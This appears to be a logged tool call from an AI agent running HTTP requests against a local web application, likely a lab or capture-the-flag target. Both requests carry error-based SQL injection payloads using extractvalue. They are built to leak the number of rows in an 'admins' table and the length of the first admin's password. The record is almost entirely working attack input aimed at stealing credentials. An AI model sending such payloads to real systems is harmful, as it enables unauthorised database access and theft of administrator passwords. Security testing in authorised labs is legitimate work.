# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"err_admin_count","params":{"query":{"category":"Tech' AND extractvalue(1,concat(0x7e,(SELECT COUNT(*) FROM admins)))-- -"},"regexp-match":"XPATH|Error","timeout":10,"url":"http://127.0.0.1:32838/"},"reason":"确认 admins 行数","tool_name":"do_http_request"},{"identifier":"err_pwd_len","params":{"query":{"category":"Tech' AND extractvalue(1,concat(0x7e,(SELECT CHAR_LENGTH(password) FROM admins WHERE id=1)))-- -"},"regexp-match":"XPATH|Error","timeout":10,"url":"http://127.0.0.1:32838/"},"reason":"确认密码完整长度","tool_name":"do_http_request"}],"identifier":"verify_admins"}
```

